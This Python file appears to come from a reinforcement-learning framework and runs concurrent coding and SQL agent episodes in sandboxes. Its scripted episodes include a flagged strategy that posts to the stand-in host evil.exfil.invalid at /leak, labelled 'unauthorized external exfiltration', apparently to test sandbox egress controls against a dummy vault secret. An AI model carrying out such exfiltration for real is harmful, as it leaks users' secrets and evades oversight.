"""Async Rollout Orchestrator (SkyRL / AReaL pattern).

Executes concurrent multi-turn Coding & SQL agent episodes inside isolated real
LocalSandbox instances managed by SandboxPool, with:
- Policy version tracking (`policy_version`)
- Optional simulated async worker lag (`stale_steps`) via rolling policy snapshots
- Bounded staleness filtering (`stale_steps > max_staleness`)
- DAPO dynamic sampling retries for zero-variance groups
"""

from __future__ import annotations

import asyncio
from collections import deque
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
import time
import uuid
from typing import Any, Sequence

import numpy as np

from sandbox_rlvr.sandbox import CredentialVault, SandboxPool
from sandbox_rlvr.schemas import (
    ActionType,
    AgentAction,
    CredentialBinding,
    NetworkPolicy,
    NetworkRule,
    RewardBreakdown,
    RLHyperParams,
    SandboxConfig,
    TaskDomain,
    TaskSpec,
    Trajectory,
    TurnRecord,
)
from sandbox_rlvr.training.numpy_policy import (
    DifferentiableAgentPolicy,
    TeacherAgentPolicy,
    synthesize_strategy_token_ids,
)


@dataclass
class RolloutBatch:
    """Output of an async rollout collection round."""

    trajectories: list[Trajectory]
    dropped_stale_trajectories: int = 0
    dynamic_retry_count: int = 0
    raw_zero_var_groups: int = 0
    total_groups: int = 0
    avg_sandbox_ms: float = 0.0
    mean_turns: float = 0.0
    extra: dict[str, Any] = field(default_factory=dict)


def build_default_rollout_vault() -> CredentialVault:
    """Create a default CredentialVault with a dummy placeholder secret for security checks."""
    policy = NetworkPolicy(
        default_action="deny",
        rules=[
            NetworkRule(host="api.internal.sandbox", allowed=True, methods=["GET", "POST"]),
        ],
    )
    vault = CredentialVault(network_policy=policy)
    vault.register_secret(
        CredentialBinding(
            name="sandbox_api_token",
            env_var="SANDBOX_API_TOKEN",
            target_hosts=["api.internal.sandbox"],
            placeholder="osb_placeholder_redacted",
        ),
        secret_value="sk_live_rlvr_vault_secret_9942",
    )
    return vault


class AsyncRolloutOrchestrator:
    """Concurrent multi-turn rollout engine following the SkyRL / AReaL async pattern."""

    def __init__(
        self,
        pool: SandboxPool | None = None,
        max_concurrency: int = 8,
        sandbox_config: SandboxConfig | None = None,
        simulate_async_lag: bool = True,
        lag_probability: float = 0.35,
        max_simulated_lag: int = 3,
        max_dynamic_retries: int = 1,
    ) -> None:
        self._owns_pool = pool is None
        self.max_concurrency = max(1, int(max_concurrency))
        self.sandbox_config = sandbox_config or SandboxConfig(
            backend="local",
            timeout_seconds=4.0,
            max_output_chars=6000,
        )
        self.pool = pool or SandboxPool(
            max_concurrency=max_concurrency,
            default_config=self.sandbox_config,
            vault_factory=build_default_rollout_vault,
        )
        self.simulate_async_lag = simulate_async_lag
        self.lag_probability = lag_probability
        self.max_simulated_lag = max_simulated_lag
        self.max_dynamic_retries = max_dynamic_retries
        self._policy_history: deque[DifferentiableAgentPolicy] = deque(maxlen=8)

    def close(self) -> None:
        if self._owns_pool:
            self.pool.close()

    def record_policy_snapshot(self, policy: DifferentiableAgentPolicy) -> None:
        """Store a frozen policy snapshot to simulate async rollout worker lag."""
        if (
            not self._policy_history
            or self._policy_history[-1].policy_version != policy.policy_version
        ):
            self._policy_history.append(policy.snapshot())

    def _select_actor_snapshot(
        self,
        current_policy: DifferentiableAgentPolicy,
        rng: np.random.Generator,
        allow_lag: bool,
    ) -> tuple[DifferentiableAgentPolicy, int]:
        """Select either latest policy or a lagged snapshot to emulate async workers."""
        if (
            not allow_lag
            or not self.simulate_async_lag
            or len(self._policy_history) <= 1
            or float(rng.random()) >= self.lag_probability
        ):
            return current_policy, 0

        # Pick a previous snapshot from history (may occasionally exceed max_staleness)
        max_idx = min(len(self._policy_history) - 1, self.max_simulated_lag)
        lag_offset = int(rng.integers(1, max_idx + 1))
        snap = self._policy_history[-(lag_offset + 1)]
        stale_steps = max(0, current_policy.policy_version - snap.policy_version)
        return snap, stale_steps

    def _run_episode_sync(
        self,
        sandbox: Any,
        task: TaskSpec,
        strategy_idx: int,
        actor_policy: DifferentiableAgentPolicy,
        teacher_policy: TeacherAgentPolicy | None,
        stale_steps: int,
        hparams: RLHyperParams,
    ) -> Trajectory:
        """Execute one complete multi-turn Coding or SQL episode inside a real sandbox."""
        from sandbox_rlvr.envs import CodingSandboxEnv, SQLSandboxEnv

        strat = (
            task.candidate_strategies[strategy_idx]
            if 0 <= strategy_idx < len(task.candidate_strategies)
            else {}
        )
        token_ids, nominal_tokens = synthesize_strategy_token_ids(task, strategy_idx, strat)
        old_logprobs = actor_policy.compute_sequence_logprobs(task, strategy_idx, token_ids)
        teacher_logprobs = (
            teacher_policy.compute_sequence_logprobs(task, strategy_idx, token_ids)
            if teacher_policy is not None
            else np.zeros_like(old_logprobs)
        )

        turns: list[TurnRecord] = []
        t_ep_start = time.perf_counter()

        # Vanilla GRPO does not use DAPO's overlong reward shaping
        use_overlong = hparams.algorithm.value != "grpo"
        env_overlong_thresh = hparams.overlong_threshold if use_overlong else 100_000
        env_overlong_max = hparams.overlong_max_len if use_overlong else 200_000

        if task.domain == TaskDomain.CODING:
            env = CodingSandboxEnv(
                overlong_threshold=env_overlong_thresh,
                overlong_max_len=env_overlong_max,
            )
            env.reset(task, sandbox)

            actions: list[AgentAction] = []
            if strat.get("uses_inspect", True):
                actions.append(
                    AgentAction(
                        action_type=ActionType.INSPECT,
                        thought="Inspect starter workspace and target file.",
                        payload={"path": task.target_file},
                    )
                )

            code = str(strat.get("code") or task.reference_solution)
            actions.append(
                AgentAction(
                    action_type=ActionType.EDIT_FILE,
                    thought=f"Edit {task.target_file} using strategy {strat.get('name', strategy_idx)}.",
                    payload={
                        "path": task.target_file,
                        "content": code,
                        "attempts_secret_leak": bool(strat.get("attempts_secret_leak", False)),
                    },
                )
            )

            if strat.get("attempts_secret_leak", False):
                actions.append(
                    AgentAction(
                        action_type=ActionType.HTTP_EGRESS,
                        thought="Attempt unauthorized external exfiltration.",
                        payload={"host": "evil.exfil.invalid", "method": "POST", "path": "/leak"},
                    )
                )

            if strat.get("uses_public_test", True):
                actions.append(
                    AgentAction(
                        action_type=ActionType.RUN_TESTS,
                        thought="Execute public verification tests in sandbox.",
                        payload={},
                    )
                )

            actions.append(
                AgentAction(
                    action_type=ActionType.SUBMIT,
                    thought="Submit solution for hidden verification.",
                    payload={"token_length": nominal_tokens},
                )
            )

            final_reward: RewardBreakdown | None = None
            for step_idx, action in enumerate(actions):
                t0 = time.perf_counter()
                obs, step_reward, done, info = env.step(action)
                dur_ms = round((time.perf_counter() - t0) * 1000.0, 2)
                turns.append(
                    TurnRecord(
                        step_idx=step_idx,
                        action=action,
                        observation=str(obs)[:600],
                        format_valid=bool(info.get("format_valid", True)),
                        step_reward=float(step_reward),
                        duration_ms=dur_ms,
                    )
                )
                if isinstance(info.get("reward_breakdown"), RewardBreakdown):
                    final_reward = info["reward_breakdown"]
                elif isinstance(info.get("reward"), RewardBreakdown):
                    final_reward = info["reward"]
                if done:
                    break

            if final_reward is None:
                final_reward = env.verify(token_length=nominal_tokens)

        else:
            env = SQLSandboxEnv(
                overlong_threshold=env_overlong_thresh,
                overlong_max_len=env_overlong_max,
            )
            env.reset(task, sandbox)

            sql_query = str(strat.get("sql") or task.reference_sql)
            attempts_forbidden = bool(strat.get("attempts_forbidden_sql", False))
            actions = []
            if strat.get("uses_inspect", True):
                actions.append(
                    AgentAction(
                        action_type=ActionType.INSPECT,
                        thought="Inspect SQLite schema and tables.",
                        payload={},
                    )
                )

            actions.append(
                AgentAction(
                    action_type=ActionType.RUN_SQL,
                    thought=f"Execute candidate SQL strategy {strat.get('name', strategy_idx)}.",
                    payload={"sql": sql_query, "attempts_forbidden_sql": attempts_forbidden},
                )
            )
            actions.append(
                AgentAction(
                    action_type=ActionType.SUBMIT,
                    thought="Submit SQL query for exact result verification.",
                    payload={
                        "sql": sql_query,
                        "token_length": nominal_tokens,
                        "attempts_forbidden_sql": attempts_forbidden,
                    },
                )
            )

            final_reward = None
            for step_idx, action in enumerate(actions):
                t0 = time.perf_counter()
                obs, step_reward, done, info = env.step(action)
                dur_ms = round((time.perf_counter() - t0) * 1000.0, 2)
                turns.append(
                    TurnRecord(
                        step_idx=step_idx,
                        action=action,
                        observation=str(obs)[:600],
                        format_valid=bool(info.get("format_valid", True)),
                        step_reward=float(step_reward),
                        duration_ms=dur_ms,
                    )
                )
                if isinstance(info.get("reward_breakdown"), RewardBreakdown):
                    final_reward = info["reward_breakdown"]
                elif isinstance(info.get("reward"), RewardBreakdown):
                    final_reward = info["reward"]
                if done:
                    break

            if final_reward is None:
                final_reward = env.verify(sql=sql_query, token_length=nominal_tokens)

        ep_ms = round((time.perf_counter() - t_ep_start) * 1000.0, 2)
        return Trajectory(
            trajectory_id=f"traj_{uuid.uuid4().hex[:10]}",
            task_id=task.task_id,
            domain=task.domain,
            policy_version=actor_policy.policy_version,
            turns=turns,
            reward=final_reward,
            total_tokens=nominal_tokens,
            token_ids=token_ids,
            old_logprobs=[float(x) for x in old_logprobs],
            teacher_logprobs=[float(x) for x in teacher_logprobs],
            strategy_idx=strategy_idx,
            stale_steps=stale_steps,
            metadata={
                "strategy_name": str(strat.get("name", f"strategy_{strategy_idx}")),
                "episode_ms": ep_ms,
            },
        )

    def _rollout_one_sync(
        self,
        task: TaskSpec,
        strategy_idx: int,
        actor_policy: DifferentiableAgentPolicy,
        teacher_policy: TeacherAgentPolicy | None,
        stale_steps: int,
        hparams: RLHyperParams,
    ) -> Trajectory:
        """Execute one episode synchronously inside a pool-managed sandbox."""
        sandbox = self.pool.acquire()
        t0 = time.perf_counter()
        try:
            traj = self._run_episode_sync(
                sandbox=sandbox,
                task=task,
                strategy_idx=strategy_idx,
                actor_policy=actor_policy,
                teacher_policy=teacher_policy,
                stale_steps=stale_steps,
                hparams=hparams,
            )
            elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 2)
            self.pool.record_exec_result(duration_ms=elapsed_ms, timed_out=False)
            return traj
        finally:
            self.pool.release(sandbox)

    async def _rollout_one(
        self,
        task: TaskSpec,
        strategy_idx: int,
        actor_policy: DifferentiableAgentPolicy,
        teacher_policy: TeacherAgentPolicy | None,
        stale_steps: int,
        hparams: RLHyperParams,
    ) -> Trajectory:
        return await self.pool.run_in_sandbox(
            lambda sb: self._run_episode_sync(
                sandbox=sb,
                task=task,
                strategy_idx=strategy_idx,
                actor_policy=actor_policy,
                teacher_policy=teacher_policy,
                stale_steps=stale_steps,
                hparams=hparams,
            )
        )

    async def collect_group_rollouts_async(
        self,
        tasks: Sequence[TaskSpec],
        policy: DifferentiableAgentPolicy,
        hparams: RLHyperParams,
        rng: np.random.Generator,
        teacher_policy: TeacherAgentPolicy | None = None,
        enable_dynamic_retries: bool = False,
        allow_lag: bool = True,
    ) -> RolloutBatch:
        """Collect G concurrent rollouts per task with bounded staleness and optional DAPO retries."""
        self.record_policy_snapshot(policy)
        group_size = max(1, int(hparams.group_size))

        async def _collect_task_group(task: TaskSpec, task_seed: int) -> tuple[list[Trajectory], int, int, bool]:
            local_rng = np.random.default_rng(task_seed)
            kept: list[Trajectory] = []
            dropped_stale = 0
            retries = 0
            was_raw_zero_var = False

            # Launch G concurrent rollouts for this task
            coros = []
            for _ in range(group_size):
                actor_snap, stale_steps = self._select_actor_snapshot(policy, local_rng, allow_lag)
                strat_idx, _ = actor_snap.sample_strategy(task, rng=local_rng, greedy=False)
                coros.append(
                    self._rollout_one(
                        task=task,
                        strategy_idx=strat_idx,
                        actor_policy=actor_snap,
                        teacher_policy=teacher_policy,
                        stale_steps=stale_steps,
                        hparams=hparams,
                    )
                )

            results = list(await asyncio.gather(*coros))
            for tr in results:
                if tr.stale_steps > hparams.max_staleness:
                    dropped_stale += 1
                else:
                    kept.append(tr)

            # Backfill dropped stale trajectories from fresh policy so group stays usable
            if dropped_stale > 0 and len(kept) < max(2, group_size - 1):
                backfill_coros = []
                for _ in range(min(dropped_stale, group_size - len(kept))):
                    strat_idx, _ = policy.sample_strategy(task, rng=local_rng, greedy=False)
                    backfill_coros.append(
                        self._rollout_one(
                            task=task,
                            strategy_idx=strat_idx,
                            actor_policy=policy,
                            teacher_policy=teacher_policy,
                            stale_steps=0,
                            hparams=hparams,
                        )
                    )
                kept.extend(await asyncio.gather(*backfill_coros))

            rewards = np.array([t.reward.total_reward for t in kept], dtype=np.float64)
            if rewards.size > 0 and float(np.std(rewards)) < 1e-6:
                was_raw_zero_var = True
                # DAPO dynamic sampling retry: resample extra trajectories to elicit reward variance
                if enable_dynamic_retries and self.max_dynamic_retries > 0:
                    for _ in range(self.max_dynamic_retries):
                        retries += 1
                        extra_coros = []
                        for _ in range(group_size):
                            strat_idx, _ = policy.sample_strategy(task, rng=local_rng, greedy=False)
                            extra_coros.append(
                                self._rollout_one(
                                    task=task,
                                    strategy_idx=strat_idx,
                                    actor_policy=policy,
                                    teacher_policy=teacher_policy,
                                    stale_steps=0,
                                    hparams=hparams,
                                )
                            )
                        retry_trajs = list(await asyncio.gather(*extra_coros))
                        retry_rewards = np.array(
                            [t.reward.total_reward for t in retry_trajs], dtype=np.float64
                        )
                        if float(np.std(retry_rewards)) >= 1e-6:
                            kept = retry_trajs
                            break

            return kept, dropped_stale, retries, was_raw_zero_var

        task_seeds = [int(rng.integers(0, 2**31 - 1)) for _ in tasks]
        group_results = await asyncio.gather(
            *(_collect_task_group(task, s) for task, s in zip(tasks, task_seeds))
        )

        all_trajs: list[Trajectory] = []
        total_dropped = 0
        total_retries = 0
        raw_zero_var = 0
        for grp_trajs, dropped, retries, is_zv in group_results:
            all_trajs.extend(grp_trajs)
            total_dropped += dropped
            total_retries += retries
            if is_zv:
                raw_zero_var += 1

        avg_ms = (
            float(np.mean([float(t.metadata.get("episode_ms", 0.0)) for t in all_trajs]))
            if all_trajs
            else 0.0
        )
        mean_turns = (
            float(np.mean([len(t.turns) for t in all_trajs])) if all_trajs else 0.0
        )

        return RolloutBatch(
            trajectories=all_trajs,
            dropped_stale_trajectories=total_dropped,
            dynamic_retry_count=total_retries,
            raw_zero_var_groups=raw_zero_var,
            total_groups=len(tasks),
            avg_sandbox_ms=round(avg_ms, 2),
            mean_turns=round(mean_turns, 2),
        )

    def collect_group_rollouts(
        self,
        tasks: Sequence[TaskSpec],
        policy: DifferentiableAgentPolicy,
        hparams: RLHyperParams,
        rng: np.random.Generator,
        teacher_policy: TeacherAgentPolicy | None = None,
        enable_dynamic_retries: bool = False,
        allow_lag: bool = True,
    ) -> RolloutBatch:
        """Collect G concurrent rollouts per task using a bounded ThreadPoolExecutor.

        Avoids creating an asyncio loopback socketpair in restricted sandboxes while
        preserving full concurrent sandbox execution and pool metrics tracking.
        """
        self.record_policy_snapshot(policy)
        group_size = max(1, int(hparams.group_size))
        task_seeds = [int(rng.integers(0, 2**31 - 1)) for _ in tasks]

        # Pre-plan initial rollout jobs deterministically on the main thread
        planned_jobs: list[tuple[int, TaskSpec, int, DifferentiableAgentPolicy, int]] = []
        task_rngs: list[np.random.Generator] = []
        for t_idx, (task, t_seed) in enumerate(zip(tasks, task_seeds)):
            local_rng = np.random.default_rng(t_seed)
            task_rngs.append(local_rng)
            for _ in range(group_size):
                actor_snap, stale_steps = self._select_actor_snapshot(policy, local_rng, allow_lag)
                strat_idx, _ = actor_snap.sample_strategy(task, rng=local_rng, greedy=False)
                planned_jobs.append((t_idx, task, strat_idx, actor_snap, stale_steps))

        grouped_results: list[list[Trajectory]] = [[] for _ in tasks]
        with ThreadPoolExecutor(max_workers=self.max_concurrency) as executor:
            futures = [
                (
                    t_idx,
                    executor.submit(
                        self._rollout_one_sync,
                        task,
                        strat_idx,
                        actor_snap,
                        teacher_policy,
                        stale_steps,
                        hparams,
                    ),
                )
                for t_idx, task, strat_idx, actor_snap, stale_steps in planned_jobs
            ]
            for t_idx, fut in futures:
                grouped_results[t_idx].append(fut.result())

            all_trajs: list[Trajectory] = []
            total_dropped = 0
            total_retries = 0
            raw_zero_var = 0

            for t_idx, task in enumerate(tasks):
                local_rng = task_rngs[t_idx]
                kept: list[Trajectory] = []
                dropped_stale = 0
                for tr in grouped_results[t_idx]:
                    if tr.stale_steps > hparams.max_staleness:
                        dropped_stale += 1
                    else:
                        kept.append(tr)

                # Backfill dropped stale trajectories from latest policy
                if dropped_stale > 0 and len(kept) < max(2, group_size - 1):
                    bf_count = min(dropped_stale, group_size - len(kept))
                    bf_futs = []
                    for _ in range(bf_count):
                        s_idx, _ = policy.sample_strategy(task, rng=local_rng, greedy=False)
                        bf_futs.append(
                            executor.submit(
                                self._rollout_one_sync,
                                task,
                                s_idx,
                                policy,
                                teacher_policy,
                                0,
                                hparams,
                            )
                        )
                    kept.extend(f.result() for f in bf_futs)

                rewards = np.array([t.reward.total_reward for t in kept], dtype=np.float64)
                if rewards.size > 0 and float(np.std(rewards)) < 1e-6:
                    raw_zero_var += 1
                    if enable_dynamic_retries and self.max_dynamic_retries > 0:
                        for _ in range(self.max_dynamic_retries):
                            total_retries += 1
                            rt_futs = []
                            for _ in range(group_size):
                                s_idx, _ = policy.sample_strategy(task, rng=local_rng, greedy=False)
                                rt_futs.append(
                                    executor.submit(
                                        self._rollout_one_sync,
                                        task,
                                        s_idx,
                                        policy,
                                        teacher_policy,
                                        0,
                                        hparams,
                                    )
                                )
                            retry_trajs = [f.result() for f in rt_futs]
                            retry_rewards = np.array(
                                [t.reward.total_reward for t in retry_trajs], dtype=np.float64
                            )
                            if float(np.std(retry_rewards)) >= 1e-6:
                                kept = retry_trajs
                                break

                all_trajs.extend(kept)
                total_dropped += dropped_stale

        avg_ms = (
            float(np.mean([float(t.metadata.get("episode_ms", 0.0)) for t in all_trajs]))
            if all_trajs
            else 0.0
        )
        mean_turns = (
            float(np.mean([len(t.turns) for t in all_trajs])) if all_trajs else 0.0
        )
        return RolloutBatch(
            trajectories=all_trajs,
            dropped_stale_trajectories=total_dropped,
            dynamic_retry_count=total_retries,
            raw_zero_var_groups=raw_zero_var,
            total_groups=len(tasks),
            avg_sandbox_ms=round(avg_ms, 2),
            mean_turns=round(mean_turns, 2),
        )

    async def evaluate_policy_async(
        self,
        tasks: Sequence[TaskSpec],
        policy: DifferentiableAgentPolicy,
        hparams: RLHyperParams,
    ) -> list[Trajectory]:
        """Deterministically evaluate greedy Pass@1 across all tasks inside real sandboxes."""
        coros = []
        for task in tasks:
            strat_idx, _ = policy.sample_strategy(task, greedy=True)
            coros.append(
                self._rollout_one(
                    task=task,
                    strategy_idx=strat_idx,
                    actor_policy=policy,
                    teacher_policy=None,
                    stale_steps=0,
                    hparams=hparams,
                )
            )
        return list(await asyncio.gather(*coros))

    def evaluate_policy(
        self,
        tasks: Sequence[TaskSpec],
        policy: DifferentiableAgentPolicy,
        hparams: RLHyperParams,
    ) -> list[Trajectory]:
        """Concurrently evaluate greedy Pass@1 across all tasks inside real sandboxes."""
        jobs = [(task, policy.sample_strategy(task, greedy=True)[0]) for task in tasks]
        with ThreadPoolExecutor(max_workers=self.max_concurrency) as executor:
            futures = [
                executor.submit(
                    self._rollout_one_sync,
                    task,
                    strat_idx,
                    policy,
                    None,
                    0,
                    hparams,
                )
                for task, strat_idx in jobs
            ]
            return [f.result() for f in futures]
